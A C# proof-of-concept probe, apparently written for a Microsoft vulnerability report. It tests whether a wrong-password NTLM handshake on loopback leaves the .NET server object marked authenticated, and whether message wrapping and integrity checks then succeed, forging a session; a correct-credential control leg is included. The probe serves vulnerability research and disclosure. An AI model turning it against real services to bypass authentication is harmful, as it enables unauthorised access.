// R24-C1 (MSRC VULN-306787 / Case 221244) — Wrap/Unwrap residue probe.
// Lab only, loopback only, test accounts only. No production service,
// no real credential: the "wrong password" below is a deliberately
// incorrect password for the runner's own local account, used only to
// reproduce the already-proven failed NTLM handshake.
//
// Question: after a wrong-password NTLM handshake ends with the server
// reporting UnknownCredentials yet IsAuthenticated=True, do the
// server-side message-protection operations actually work (a forged
// session), or do they all fail/throw?
// Prediction (static, unproven live): every Wrap/Unwrap/UnwrapInPlace/
// ComputeIntegrityCheck/VerifyIntegrityCheck gates on !IsAuthenticated
// (passes, flag is true) but the Windows PAL works on a disposed security
// context, so GenericFailure / ObjectDisposedException / InvalidToken /
// MessageAltered — NOT Completed.
// Verdict rule: SESSION-FORGERY = YES only if even one server
// post-failure operation returns Completed/true on attacker input;
// if all throw or return an error status, SESSION-FORGERY = NO.
using System.Net;
using System.Net.Security;
using System.Text;

static class Log
{
    public static void Line(string s) { Console.WriteLine(s); Console.Out.Flush(); }
}

class Program
{
    static bool _anyCompleted;
    static bool _controlOk = true;

    static int Main()
    {
        Log.Line("R24-WRAP-START utc=" + DateTime.UtcNow.ToString("o"));
        Log.Line("machine=" + Environment.MachineName + " user=" + Environment.UserName + " domain=" + Environment.UserDomainName);
        Log.Line("os=" + Environment.OSVersion + " runtime=" + Environment.Version);

        // ---- Leg A: failed handshake (wrong password) ----
        Log.Line("LEG-A-START wrong-password NTLM handshake");
        var wrongCred = new NetworkCredential(Environment.UserName, "WrongPassword123!", Environment.UserDomainName);
        var (clientA, serverA) = Handshake(wrongCred, "LEG-A");
        bool reproduced = false;
        if (serverA != null)
        {
            Log.Line($"LEG-A server IsAuthenticated={serverA.IsAuthenticated} IsEncrypted={serverA.IsEncrypted} IsSigned={serverA.IsSigned} IsServer={serverA.IsServer} Package={serverA.Package}");
            Log.Line($"LEG-A client IsAuthenticated={clientA?.IsAuthenticated}");
            // The reproduction criterion is the pair seen in the 3 prior runs:
            // final handshake status UnknownCredentials AND server IsAuthenticated=True.
            reproduced = serverA.IsAuthenticated; // status logged per round in Handshake
            Log.Line("LEG-A reproduced(IsAuthenticated=True)=" + reproduced);
        }
        else Log.Line("LEG-A server=null (handshake object creation failed)");

        if (serverA != null && clientA != null && reproduced)
        {
            ProbeFailedServer(serverA, clientA);
        }
        else
        {
            Log.Line("LEG-A-SKIP post-failure probes not run: handshake did not reproduce");
        }

        // ---- Leg B (control): successful handshake, default credentials ----
        Log.Line("LEG-B-START control handshake (default credentials)");
        var (clientB, serverB) = Handshake(CredentialCache.DefaultNetworkCredentials, "LEG-B");
        if (serverB != null && clientB != null)
        {
            Log.Line($"LEG-B server IsAuthenticated={serverB.IsAuthenticated} client IsAuthenticated={clientB.IsAuthenticated}");
            if (!serverB.IsAuthenticated || !clientB.IsAuthenticated) { Log.Line("LEG-B-CONTROL-FAIL handshake did not authenticate"); _controlOk = false; }
            else ProbeControl(serverB, clientB);
        }
        else { Log.Line("LEG-B-CONTROL-FAIL handshake objects null"); _controlOk = false; }

        Log.Line("CONTROL-OK=" + _controlOk);
        Log.Line("ANY-POST-FAILURE-COMPLETED=" + _anyCompleted);
        if (!_controlOk) Log.Line("VERDICT=INCONCLUSIVE control leg failed, a negative result in Leg A is not meaningful");
        else if (_anyCompleted) Log.Line("VERDICT SESSION-FORGERY = YES");
        else Log.Line("VERDICT SESSION-FORGERY = NO");
        Log.Line("R24-WRAP-END");
        return _controlOk ? 0 : 2;
    }

    static (NegotiateAuthentication?, NegotiateAuthentication?) Handshake(ICredentials cred, string tag)
    {
        NegotiateAuthentication? client = null;
        NegotiateAuthentication? server = null;
        try
        {
            client = new NegotiateAuthentication(new NegotiateAuthenticationClientOptions
            {
                Package = "NTLM",
                Credential = cred,
                TargetName = "HOST/localhost",
                RequiredProtectionLevel = ProtectionLevel.SignAndSeal,
            });
            server = new NegotiateAuthentication(new NegotiateAuthenticationServerOptions
            {
                Package = "NTLM",
                Credential = CredentialCache.DefaultNetworkCredentials,
                RequiredProtectionLevel = ProtectionLevel.SignAndSeal,
            });
        }
        catch (Exception ex) { Log.Line(tag + " ctor THROW " + ex.GetType().FullName + ": " + ex.Message); return (null, null); }

        byte[]? token = null;
        var lastClient = NegotiateAuthenticationStatusCode.ContinueNeeded;
        var lastServer = NegotiateAuthenticationStatusCode.ContinueNeeded;
        for (int round = 0; round < 10; round++)
        {
            try
            {
                token = client.GetOutgoingBlob(token, out lastClient);
                Log.Line($"{tag} round={round} client GetOutgoingBlob status={lastClient} IsAuthenticated={client.IsAuthenticated} tokenLen={(token == null ? -1 : token.Length)}");
            }
            catch (Exception ex) { Log.Line($"{tag} round={round} client GetOutgoingBlob THROW {ex.GetType().FullName}: {ex.Message} IsAuthenticated={client.IsAuthenticated}"); break; }
            if (lastClient != NegotiateAuthenticationStatusCode.ContinueNeeded) break;
            try
            {
                token = server.GetOutgoingBlob(token, out lastServer);
                Log.Line($"{tag} round={round} server GetOutgoingBlob status={lastServer} IsAuthenticated={server.IsAuthenticated} tokenLen={(token == null ? -1 : token.Length)}");
            }
            catch (Exception ex) { Log.Line($"{tag} round={round} server GetOutgoingBlob THROW {ex.GetType().FullName}: {ex.Message} IsAuthenticated={server.IsAuthenticated}"); break; }
            if (lastServer != NegotiateAuthenticationStatusCode.ContinueNeeded) break;
            if (token == null) { Log.Line(tag + " round=" + round + " server returned null token, stopping"); break; }
        }
        Log.Line($"{tag} final clientStatus={lastClient} serverStatus={lastServer} server.IsAuthenticated={server.IsAuthenticated} client.IsAuthenticated={client.IsAuthenticated}");
        return (client, server);
    }

    static void ProbeFailedServer(NegotiateAuthentication server, NegotiateAuthentication client)
    {
        Log.Line("LEG-A-PROBE-START server post-failure message-protection ops");
        byte[] plain = Encoding.UTF8.GetBytes("R24-WRAP-TEST");
        byte[] dummy = new byte[] { 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16 };

        // Client-side Wrap/MIC attempts first: what bytes (if any) does the
        // failed client produce for the server to unwrap/verify?
        byte[]? clientWrapped = null;
        try { clientWrapped = client.Wrap(plain, false, out var st); Log.Line("LEG-A client Wrap(plain) status=" + st + " len=" + (clientWrapped == null ? -1 : clientWrapped.Length)); }
        catch (Exception ex) { Log.Line("LEG-A client Wrap(plain) THROW " + ex.GetType().FullName + ": " + ex.Message); }
        byte[]? clientMic = null;
        try { clientMic = client.ComputeIntegrityCheck(plain, out var st); Log.Line("LEG-A client ComputeIntegrityCheck status=" + st + " len=" + (clientMic == null ? -1 : clientMic.Length)); }
        catch (Exception ex) { Log.Line("LEG-A client ComputeIntegrityCheck THROW " + ex.GetType().FullName + ": " + ex.Message); }

        // (b1) server Wrap, plain then encrypt
        TryWrap(server, plain, false, "LEG-A server Wrap(plain,encrypt=false)");
        TryWrap(server, plain, true, "LEG-A server Wrap(plain,encrypt=true)");
        // (b2) server Unwrap / UnwrapInPlace over client-Wrap bytes, then dummy
        byte[] unwrapInput = clientWrapped ?? dummy;
        Log.Line("LEG-A Unwrap input source=" + (clientWrapped != null ? "client-Wrap" : "dummy (client Wrap produced nothing)"));
        TryUnwrap(server, unwrapInput, "LEG-A server Unwrap(client-Wrap-or-dummy)");
        TryUnwrap(server, dummy, "LEG-A server Unwrap(dummy)");
        TryUnwrapInPlace(server, (byte[])unwrapInput.Clone(), "LEG-A server UnwrapInPlace(client-Wrap-or-dummy)");
        TryUnwrapInPlace(server, (byte[])dummy.Clone(), "LEG-A server UnwrapInPlace(dummy)");
        // (b3) server ComputeIntegrityCheck
        try { var mic = server.ComputeIntegrityCheck(plain, out var st); Log.Line("LEG-A server ComputeIntegrityCheck status=" + st + " len=" + (mic == null ? -1 : mic.Length) + (st == NegotiateAuthenticationStatusCode.Completed ? " COMPLETED" : "")); if (st == NegotiateAuthenticationStatusCode.Completed) _anyCompleted = true; }
        catch (Exception ex) { Log.Line("LEG-A server ComputeIntegrityCheck THROW " + ex.GetType().FullName + ": " + ex.Message); }
        // (b4) server VerifyIntegrityCheck over the client's MIC — decisive cross-check
        byte[] micInput = clientMic ?? dummy;
        Log.Line("LEG-A VerifyIntegrityCheck MIC source=" + (clientMic != null ? "client-MIC" : "dummy (client MIC produced nothing)"));
        try { bool ok = server.VerifyIntegrityCheck(plain, micInput, out var st); Log.Line($"LEG-A server VerifyIntegrityCheck(client-MIC) status={st} result={ok}" + (st == NegotiateAuthenticationStatusCode.Completed && ok ? " COMPLETED" : "")); if (st == NegotiateAuthenticationStatusCode.Completed && ok) _anyCompleted = true; }
        catch (Exception ex) { Log.Line("LEG-A server VerifyIntegrityCheck(client-MIC) THROW " + ex.GetType().FullName + ": " + ex.Message); }
        Log.Line("LEG-A-PROBE-END anyCompleted=" + _anyCompleted);
    }

    static void TryWrap(NegotiateAuthentication server, byte[] input, bool encrypt, string label)
    {
        try { var r = server.Wrap(input, encrypt, out var st); Log.Line(label + " status=" + st + " len=" + (r == null ? -1 : r.Length) + (st == NegotiateAuthenticationStatusCode.Completed ? " COMPLETED" : "")); if (st == NegotiateAuthenticationStatusCode.Completed) _anyCompleted = true; }
        catch (Exception ex) { Log.Line(label + " THROW " + ex.GetType().FullName + ": " + ex.Message); }
    }

    static void TryUnwrap(NegotiateAuthentication server, byte[] input, string label)
    {
        try { var r = server.Unwrap(input, out bool wasEnc, out var st); Log.Line(label + " status=" + st + " wasEncrypted=" + wasEnc + " len=" + (r == null ? -1 : r.Length) + (st == NegotiateAuthenticationStatusCode.Completed ? " COMPLETED" : "")); if (st == NegotiateAuthenticationStatusCode.Completed) _anyCompleted = true; }
        catch (Exception ex) { Log.Line(label + " THROW " + ex.GetType().FullName + ": " + ex.Message); }
    }

    static void TryUnwrapInPlace(NegotiateAuthentication server, byte[] input, string label)
    {
        try { server.UnwrapInPlace(input, out int off, out int cnt, out bool wasEnc, out var st); Log.Line(label + $" status={st} wasEncrypted={wasEnc} offset={off} count={cnt}" + (st == NegotiateAuthenticationStatusCode.Completed ? " COMPLETED" : "")); if (st == NegotiateAuthenticationStatusCode.Completed) _anyCompleted = true; }
        catch (Exception ex) { Log.Line(label + " THROW " + ex.GetType().FullName + ": " + ex.Message); }
    }

    static void ProbeControl(NegotiateAuthentication server, NegotiateAuthentication client)
    {
        Log.Line("LEG-B-PROBE-START control round-trip (must be Completed/true)");
        byte[] plain = Encoding.UTF8.GetBytes("R24-CONTROL-TEST");
        try
        {
            var wrapped = client.Wrap(plain, true, out var st1);
            Log.Line("LEG-B client Wrap(encrypt=true) status=" + st1 + " len=" + (wrapped == null ? -1 : wrapped.Length));
            if (st1 != NegotiateAuthenticationStatusCode.Completed || wrapped == null) { Log.Line("LEG-B-CONTROL-FAIL client Wrap"); _controlOk = false; return; }
            var unwrapped = server.Unwrap(wrapped, out bool wasEnc, out var st2);
            Log.Line("LEG-B server Unwrap status=" + st2 + " wasEncrypted=" + wasEnc + " text=" + (unwrapped == null ? "<null>" : Encoding.UTF8.GetString(unwrapped)));
            if (st2 != NegotiateAuthenticationStatusCode.Completed || unwrapped == null || !unwrapped.SequenceEqual(plain)) { Log.Line("LEG-B-CONTROL-FAIL server Unwrap round-trip"); _controlOk = false; return; }
            var mic = client.ComputeIntegrityCheck(plain, out var st3);
            Log.Line("LEG-B client ComputeIntegrityCheck status=" + st3 + " len=" + (mic == null ? -1 : mic.Length));
            if (st3 != NegotiateAuthenticationStatusCode.Completed || mic == null) { Log.Line("LEG-B-CONTROL-FAIL client MIC"); _controlOk = false; return; }
            bool ok = server.VerifyIntegrityCheck(plain, mic, out var st4);
            Log.Line("LEG-B server VerifyIntegrityCheck status=" + st4 + " result=" + ok);
            if (st4 != NegotiateAuthenticationStatusCode.Completed || !ok) { Log.Line("LEG-B-CONTROL-FAIL server VerifyIntegrityCheck"); _controlOk = false; return; }
            Log.Line("LEG-B-CONTROL-PASS Wrap/Unwrap/MIC round-trip Completed/true");
        }
        catch (Exception ex) { Log.Line("LEG-B-CONTROL-FAIL THROW " + ex.GetType().FullName + ": " + ex.Message); _controlOk = false; }
    }
}
